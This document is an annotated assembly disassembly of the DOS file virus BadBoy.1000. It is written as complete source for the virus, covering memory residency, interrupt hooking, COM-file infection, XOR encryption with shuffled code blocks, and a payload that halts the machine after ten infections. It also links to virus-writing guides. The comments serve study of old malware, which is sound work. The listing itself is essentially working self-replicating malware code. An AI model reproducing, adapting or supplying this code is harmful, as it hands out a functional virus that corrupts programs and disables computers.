; Disassembly of `Virus.DOS.BadBoy.1000.a`.
;
; Source: COM file (MD5: cc1584c8758dca16114fa7408895a0f9).
;
; Cross-reference: BADBOY.reference.asm documents a related Metal Thunder Viri 1.2b
; image (MD5: f67411082e471f5f8e49e71a6556b9a9). The images share the core layout.
; They differ in the message and credit strings, seed trailer, and rejection jump.
;
; Resources:
;
; - A Basic Virus Writing Primer (PSP): http://vxheaven.org/lib/static/vdat/tubasvir.htm
; - Dark Angel's Chewy Virus Writing Guide (MCB): http://vxheaven.org/lib/static/vdat/tuda0005.htm
; - SFT's and Their Usage: http://www.textfiles.com/virus/datut007.txt

                        org 100h

allocated_memory_segments: equ 0C0h         ; paragraphs (3072 bytes)
infection_max_file_size:   equ 0F000h        ; exclusive limit on the low word of the DOS file size
infections_number_trigger: equ 0Ah
bios_timer_addr:           equ 46Ch          ; BIOS timer ticks since midnight
block_copied_mask:         equ 8000h
blocks_number:             equ 8
com_file_entrypoint:       equ 100h
dos_330_offset_int21:      equ 1460h         ; hard-coded write-service offset for DOS 3.30

; The 1000-byte core consists of a 45h-byte header and 3A3h bytes of relocatable blocks.
; The saved host head is at most 1000 bytes. The written prefix is 1001 bytes and
; includes one byte beyond the core (see unused_byte).
virus_size:                equ 3E8h

mcb_relative_position:         equ 0
mcb_available_memory_segments: equ 3
last_mcb_marker:               equ 5Ah

psp_top_of_current_program_segment: equ 2

sft_file_open_mode:      equ 2
sft_file_time:           equ 0Dh
sft_file_date:           equ 0Fh
sft_file_size_ofs:       equ 11h
sft_file_current_ofs:    equ 15h

; ---------------------------------------------------------------------------
; VIRUS
; ---------------------------------------------------------------------------

virus_begin:

; ---------------------------------------------------------------------------
; HEADER/VARIABLES
; ---------------------------------------------------------------------------

virus_header:
                        ; The initializer or cipher returns to the installer via this stack word.
                        push    word [cs:addr_residence_check]
                        push    cs
                        pop     ds
                        jmp     word [cs:addr_decryption_routine]  ; jump_to_decryptor
end_of_virus_header:

; ---------------------------------------------------------------------------

current_writing_location:  dw 0              ; next resident block destination during installation

infections_counter:  db 0                    ; counts visits to the post-append continuation

file_original_size:  dw 2                    ; low word of host size, two bytes in the seed
file_original_time:  dw 0
file_original_date:  dw 0

alternate_original_int21_address: dd 0       ; write service, normally the saved INT 21h vector
int13_address:                    dd 0       ; DOS disk-chain pointer, exchanged with the IVT during writes
original_int21_addr:              dd 0
original_int24_addr:              dd 0

; The address and length tables are parallel. The transient table keeps the source
; offsets while the resident table receives the packed offsets in the same slots.
block_addresses:
addr_decryption_routine:       dw jump_to_decryptor        ; not encrypted
addr_residence_check:          dw residence_check
addr_process_interrupts:       dw process_interrupts
addr_exit_memory_installation: dw exit_memory_installation
addr_payload:                  dw payload
addr_int24_handler:            dw int24_handler            ; not encrypted
addr_int21_handler:            dw int21_handler
addr_infect_file:              dw infect_file

block_lengths:          dw 25h, 0B4h, 68h, 3Dh, 35h, 2Ah, 87h, 13Fh

end_of_variables_section:

blocks_start:

; ---------------------------------------------------------------------------
; BLOCK 1: EN/DECRYPTION ROUTINE
; ---------------------------------------------------------------------------

; The same XOR pass encrypts or decrypts six blocks. The fixed header, cipher block
; and INT 24h block stay plaintext. AL mode uses the low byte of the block's start
; offset for the whole block. BL mode uses the low byte of each byte's current offset.
; Both modes use COM-relative offsets, so the resident core also starts at 0100h.

decryption_routine:
                        mov     bx, addr_residence_check ; start from this block
                        mov     cx, blocks_number - 2  ; excluding this ...

blocks_decryption_loop:
                        cmp     bx, addr_int24_handler ; ... and the int 24 handler
                        jnz     short prepare_decryption
                        add     bx, 2

prepare_decryption:
                        push    bx
                        push    cx
                        mov     ax, [bx]     ; AL holds the block's start key in AL mode
                        mov     cx, [bx + block_lengths - block_addresses]
                        mov     bx, ax       ; block address

addr_decryption_loop:
                        xor     [bx], al
decryption_function_modifier: equ $ - 1
                        inc     bx
                        loop    addr_decryption_loop

                        pop     cx           ; pop [addresses] count
                        pop     bx           ; pop address
                        add     bx, 2        ; next address!
                        loop    blocks_decryption_loop
                        retn

; ---------------------------------------------------------------------------
; BLOCK 2: RESIDENCE
; ---------------------------------------------------------------------------

; Compare the 11-byte entry signature with ES:0100h, where ES is the PSP's
; allocation-end segment. The comparison and the early copies assume DF=0.
residence_check:
                        mov     es, word [cs:psp_top_of_current_program_segment]
                        mov     di, virus_begin
                        mov     si, virus_begin
                        mov     cx, end_of_virus_header - virus_header - 1
                        repe cmpsb
                        jnz     short check_if_last_mcb
                        jmp     word [cs:addr_exit_memory_installation]

check_if_last_mcb:      mov     ax, cs
                        dec     ax
                        mov     ds, ax
                        cmp     byte [mcb_relative_position], last_mcb_marker
                        jz      short allocate_memory
                        jmp     word [cs:addr_exit_memory_installation]

; Carve the resident segment out of the last MCB by adjusting its paragraph count
; and the PSP allocation end directly. The code assumes the block is large enough.
allocate_memory:
                        sub     word [mcb_available_memory_segments], allocated_memory_segments
                        mov     ax, es
                        sub     ax, allocated_memory_segments
                        mov     es, ax
                        mov     [10h + psp_top_of_current_program_segment], ax ; DS = CS - 1 paragraph; PSP begins at DS:0010h

                        push    cs
                        pop     ds
                        mov     byte [cs:infections_counter], 0

copy_head_section:
                        mov     di, virus_begin ; es = virus residence segment
                        mov     cx, end_of_variables_section - virus_header
                        mov     si, virus_begin ; ds = cs
                        rep movsb
                        mov     bx, [cs:block_addresses]
                        add     bx, decryption_function_modifier - decryption_routine
                        xor     byte [bx], 18h ; toggle the XOR ModR/M register field between AL and BL
                        mov     cx, blocks_number
                        mov     word [current_writing_location], blocks_start

randomized_blocks_copy:
                        push    cx
                        call    choose_random_block ; bx -> block ptr address
                        push    bx
                        mov     ax, [bx]     ; ax = block address
                        push    ax
                        add     bx, block_lengths - block_addresses
                        mov     cx, [bx]     ; cx = block size
                        pop     si           ; ds = cs; si = block address
                        pop     bx           ; bx = block ptr address
                                             ; es = virus res. segment; di = currently writing address
                        xchg    di, word [current_writing_location]
                        mov     [es:bx], di  ; store the current writing location in the block ptr
                        rep movsb
                        xchg    di, word [current_writing_location]
                        mov     ax, block_copied_mask
                        or      [bx], ax     ; mark the block as copied (bx = block ptr address)
                        pop     cx
                        loop    randomized_blocks_copy

clear_blocks_copied_mask:
                        mov     cl, blocks_number
                        not     ax           ; ax = block_copied_mask
                        mov     bx, block_addresses
clear_block_copied_mask_loop:
                        and     [bx], ax     ; unmask list entry (ax = NOT(block_copied_mask))
                        add     bx, 2
                        loop    clear_block_copied_mask_loop
                        jmp     word [cs:addr_process_interrupts]

choose_random_block:
                        push    cx
                        push    es
                        xor     cx, cx
                        mov     es, cx

; The low three BIOS tick bits select a table slot. A used slot causes polling until
; an unused slot appears. With consecutive ticks and no missed slots, the order is
; a rotation of the original table.
; The short-immediate AND and NOP occupy the same space as the longer AND encoding.
random_loop:
                        mov     bx, [es:bios_timer_addr]
                        and     bx, 7
                        nop
                        shl     bx, 1
                        add     bx, block_addresses
                        test    word [bx], block_copied_mask
                        jnz     short random_loop
                        pop     es
                        pop     cx
                        retn

; ---------------------------------------------------------------------------
; BLOCK 3: PROCESS INTERRUPTS
; ---------------------------------------------------------------------------

process_interrupts:                          ; transient code with ES = resident segment
                        xor ax,ax
                        mov ds,ax
                        mov ax,[21h * 4]
                        mov [es:original_int21_addr],ax
                        mov ax,[21h * 4 + 2]
                        mov [es:original_int21_addr + 2],ax

                        mov ah, 30h          ; get DOS version
                        int 21h
                        cmp ax, 1E03h        ; AL = major 3, AH = minor 30 decimal
                        jnz short not_dos_330

                        mov word [es:alternate_original_int21_address], dos_330_offset_int21
                        mov ax, 1203h
                        push ds
                        int 2Fh              ; => Return: DS = segment of IBMDOS.COM/MSDOS.SYS
                        mov [es:alternate_original_int21_address + 2],ds
                        pop ds
                        jmp short hijack_int21

                        nop

not_dos_330:
                        mov ax,[21h * 4]
                        mov [es:alternate_original_int21_address],ax
                        mov ax,[21h * 4 + 2]
                        mov [es:alternate_original_int21_address + 2],ax

hijack_int21:
                        cli
                        mov ax,[es:addr_int21_handler]
                        mov [21h * 4],ax
                        mov ax,es
                        mov [21h * 4 + 2],ax
                        sti

find_int13_address:
                        mov cx,es
                        mov ah,13h           ; exchange DOS disk-driver pointers
                        int 2Fh              ; returns the prior DOS disk handler in DS:DX
                                             ; and the prior shutdown/warm-boot restore pointer in ES:BX

                        push es
                        mov es,cx
                        mov [es:int13_address],dx
                        mov [es:int13_address + 2],ds
                        pop es
                        int 2Fh              ; exchange the returned pointers back into DOS

                        jmp word [cs:addr_exit_memory_installation]

; ---------------------------------------------------------------------------
; BLOCK 4: EXIT MEMORY INSTALLATION
; ---------------------------------------------------------------------------

; Copy the restore stub beyond the loaded body and saved host bytes, then return
; into that copy so restoring CS:0100h can overwrite the original code safely.
exit_memory_installation:
                        push cs
                        push cs
                        pop ds
                        pop es
                        mov si, [cs:addr_exit_memory_installation]
                        add si, restore_host_header - exit_memory_installation
                        nop
                        mov di, [cs:file_original_size] ; stub destination = original size + 04E9h
                        add di, original_file_content_buffer
                        push di
                        mov cx, end_of_restore_host_header - restore_host_header
                        cld
                        rep movsb
                        ret

restore_host_header:
                        mov si, [cs:file_original_size] ; use the old EOF for longer hosts
                        add si, com_file_entrypoint
                        cmp si, com_file_entrypoint + virus_size + 1
                        jae short host_was_longer_than_virus_size

; For short hosts the saved bytes start immediately after the 1001-byte prefix.
                        mov si, com_file_entrypoint + virus_size + 1

host_was_longer_than_virus_size:
                        mov di, com_file_entrypoint
                        mov cx, virus_size   ; always restore 1000 bytes, including on a short host
                        rep movsb
                        mov ax, com_file_entrypoint
                        push ax
                        ret
end_of_restore_host_header:

; ---------------------------------------------------------------------------
; BLOCK 5: PAYLOAD
; ---------------------------------------------------------------------------

payload:
                        mov     ah, 9
                        mov     dx, word [addr_payload]
                        add     dx, message - payload
                        nop
                        push    cs
                        pop     ds
                        int     21h          ; print string in DS:DX, terminated by "$"

                        cli
                        hlt

message:                db 0Dh, 0Ah, 'The bad boy halt your system ...', 7, 7, '$'

; ---------------------------------------------------------------------------
; BLOCK 6: INT 24 HANDLER
; ---------------------------------------------------------------------------

int24_handler:

                        mov al, 3            ; fail the DOS critical-error operation
                        iret

; NUL-terminated author credit in the plaintext INT 24h block.

                        db 'The Bad Boy virus, Copyright (C) 1991.', 0

; ---------------------------------------------------------------------------
; BLOCK 7: INT 21 HANDLER
; ---------------------------------------------------------------------------

int21_handler:
                        push    bx
                        push    si
                        push    di
                        push    es
                        push    ax
                        cmp     ax, 4B00h    ; DOS EXEC load-and-execute, DS:DX points to the pathname
                        jz      short save_int24_original_address
                        jmp     short execute_original_int21

                        nop

save_int24_original_address:
                        push    ds
                        push    cs
                        pop     es
                        xor     ax, ax
                        mov     ds, ax
                        mov     si, 24h * 4
                        mov     di, original_int24_addr
                        movsw
                        movsw

disable_int24:
                        mov     ax, word [cs:addr_int24_handler]
                        cli
                        mov     [24h * 4], ax
                        mov     ax, cs
                        mov     [24h * 4 + 2], ax
                        sti

                        pop     ds
                        mov     ax, 3D00h    ; open read-only (see store_file_attributes for the SFT mode change)
                        pushf
                        call    word far [cs:original_int21_addr]
                        jb      short restore_original_int_24
                        mov     bx, ax       ; file handle
                        call    word [cs:addr_infect_file]
                        pushf                ; preserve the infector's result across the close call
                        mov     ah, 3Eh      ; close file
                        pushf
                        call    word far [cs:original_int21_addr]
                        popf
                        jb      short restore_original_int_24
                        push    ds
                        cli

; The infector returns CF clear once it has swapped the disk vector, even if the
; prefix write failed. CF set takes the early-rejection path before the swap.
restore_int13:
                        xor     ax, ax
                        mov     ds, ax
                        mov     ax, word [cs:int13_address]
                        xchg    ax, [13h * 4]
                        mov     word [cs:int13_address], ax
                        mov     ax, word [cs:int13_address + 2]
                        xchg    ax, [13h * 4 + 2]
                        mov     word [cs:int13_address + 2], ax
                        sti
                        pop     ds

restore_original_int_24:
                        push    ds
                        xor     ax, ax
                        mov     ds, ax
                        mov     ax, word [cs:original_int24_addr]
                        mov     [24h * 4], ax
                        mov     ax, word [cs:original_int24_addr + 2]
                        mov     [24h * 4 + 2], ax
                        pop     ds

execute_original_int21:
                        pop     ax
                        pop     es
                        pop     di
                        pop     si
                        pop     bx
                        jmp     word far [cs:original_int21_addr]

; ---------------------------------------------------------------------------
; BLOCK 8: INFECTION
; ---------------------------------------------------------------------------

; DOS file services use the JFT (Job File Table) and SFT (System File Table). The
; size and position accesses here touch only their low words. The eligibility
; checks use the file's contents and size and ignore the pathname extension.
infect_file:
                        push    cx
                        push    dx
                        push    ds
                        push    es
                        push    di
                        push    bp
                        push    bx
                        mov     ax, 1220h       ; Get Job File Table entry for file handle
                        int     2Fh             ; Return: ES:DI -> JFT entry

                        mov     bl, [es:di]
                        xor     bh, bh
                        mov     ax, 1216h       ; Get System File Table entry; BX = SFT entry number from JFT
                        int     2Fh             ; Return: ES:DI -> SFT entry

                        pop     bx
                        mov     ax, [es:di + sft_file_size_ofs]
                        cmp     ax, infection_max_file_size
                        jb      short store_file_attributes
                        jmp     exit_infection

store_file_attributes:
                        mov     word [es:di + sft_file_open_mode], 2 ; set file open mode to read/write
                        mov     ax, [es:di + sft_file_size_ofs]
                        mov     word [cs:file_original_size], ax
                        mov     ax, [es:di+sft_file_time]
                        mov     word [cs:file_original_time], ax
                        mov     ax, [es:di+sft_file_date]
                        mov     word [cs:file_original_date], ax

                        push    cs
                        pop     ds
                        mov     dx, original_file_content_buffer
                        mov     cx, virus_size
                        mov     ah, 3Fh      ; read file
                        pushf
                        call    word far [cs:original_int21_addr]
                        jnb     short check_if_exe_file
                        jmp     exit_infection

check_if_exe_file:
                        mov     bp, ax       ; actual bytes read, up to virus_size
                        mov     si, dx       ; resident buffer holding the saved host head
                        mov     ax, 'ZM'     ; reject the on-disk byte order ZM
                        cmp     ax, [si]
                        jnz     short check_if_exe_file_2
                        jmp     exit_infection

check_if_exe_file_2:
                        xchg    ah, al       ; also reject MZ
                        cmp     ax, [si]
                        jnz     short check_if_file_is_infected
                        jmp     exit_infection

; Compare the first 11 entry bytes as a signature. Both this comparison and the
; two-byte magic check can read old buffer contents after a short read.
check_if_file_is_infected:
                        push    es
                        push    di
                        push    cs
                        pop     es
                        mov     si, virus_header
                        mov     di, dx
                        mov     cx, end_of_virus_header - virus_header - 1
                        repe cmpsb
                        pop     di
                        pop     es
                        jnz     short file_is_not_infected
                        jmp     exit_infection

file_is_not_infected:
                        mov     word [es:di + sft_file_current_ofs], 0
                        push    es
                        push    di
                        mov     si, word [cs:addr_infect_file]
                        add     si, write_virus - infect_file
                        xor     di, di
                        push    cs
                        pop     es
                        mov     cx, end_of_write_virus - write_virus
                        cld
                        rep movsb
                        pop     di
                        pop     es
                        mov     si, word [cs:addr_infect_file]
                        add     si, infection_closure - infect_file
                        push    si
                        xor     si, si
                        push    si
                        push    ds

; Exchange the current INT 13h vector with the DOS disk-chain pointer captured
; during installation. The swap displaces the previous IVT entry during writes.
replace_int13:
                        cli
                        xor     ax, ax
                        mov     ds, ax
                        mov     ax, word [cs:int13_address]
                        xchg    ax, [13h * 4]
                        mov     word [cs:int13_address], ax
                        mov     ax, word [cs:int13_address + 2]
                        xchg    ax, [13h * 4 + 2]
                        mov     word [cs:int13_address + 2], ax

                        sti
                        pop     ds
                        retn                 ; enter the resident copy of write_virus at CS:0000h

; This routine executes from a copy outside the eight blocks because it encrypts
; six of them before the prefix write. The second XOR pass restores them before
; any return into the blocks. The code uses carry from the first write and ignores
; the returned byte counts from both writes.
write_virus:
                        push    bx
                        call    [cs:addr_decryption_routine] ; encrypt the six blocks
                        pop     bx
                        mov     dx, virus_begin
                        mov     ah, 40h      ; write to file
                        mov     cx, virus_size + 1
                        pushf
                        call    word far [cs:alternate_original_int21_address]
                        pushf
                        push    bx
                        call    [cs:addr_decryption_routine] ; restore the six blocks to plaintext
                        pop     bx
                        popf
                        jnc     short infection_successful

                        pop     ax           ; prefix write failed: discard the timestamp continuation
                        mov     ax, word [cs:addr_infect_file]
                        add     ax, exit_infection_2 - infect_file
                        push    ax
                        retn

; With CF clear after the prefix write, append the bytes actually read at the
; current EOF (using its low word). RET goes to the timestamp and count
; continuation even when the append fails.
infection_successful:
                        mov     ax, [es:di + sft_file_size_ofs]
                        mov     [es:di + sft_file_current_ofs], ax
                        mov     dx, original_file_content_buffer
                        mov     cx, bp       ; saved host bytes actually read (<= virus_size)
                        mov     ah, 40h      ; write to file
                        pushf
                        call    word far [cs:alternate_original_int21_address]
                        retn
end_of_write_virus:

; Attempt to restore the timestamp, then advance the counter even on append or
; timestamp failure. Reaching 10 prints the message and halts the machine.
infection_closure:
                        mov     ax, 5701h    ; write timestamp
                        mov     cx, word [cs:file_original_time]
                        mov     dx, word [cs:file_original_date]
                        pushf
                        call    word far [cs:original_int21_addr]
                        inc     byte [cs:infections_counter]
                        cmp     byte [cs:infections_counter], infections_number_trigger
                        jnz     short exit_infection_2
                        call    word [cs:addr_payload]
                        jmp     short exit_infection_2

; This listing's rejection jump stays within the infector and uses its register
; epilogue. The related reference jumps beyond the packed block on this path.
exit_infection:
                        stc
                        jmp     short exit_infection_3

exit_infection_2:
                        clc

exit_infection_3:
                        pop     bp
                        pop     di
                        pop     es
                        pop     ds
                        pop     dx
                        pop     cx
                        retn

; COM offset 04E8h lies just past the copied core, so the resident value comes from
; the previous contents of the allocation. A full prefix write includes that byte.
; On a host of at least 1001 bytes it overwrites file offset 03E8h, which is outside
; the 1000-byte saved head and stays overwritten when the host is restored.
unused_byte             db 0                 ; value in the seed image

; ---------------------------------------------------------------------------

; Offset 04E9h holds the seed's two-byte host in the loaded COM. In the separate
; resident segment this offset starts the 1000-byte buffer for saved host bytes.
original_file_content_buffer:
                        int     20h

; Seed-only bootstrap. The core starts plaintext, so initialize the cipher
; pointer for later use and return directly to residence_check. The host
; restore stub is later copied over this bootstrap in the transient segment.
jump_to_decryptor:
                        mov     word [cs:addr_decryption_routine], decryption_routine
                        retn
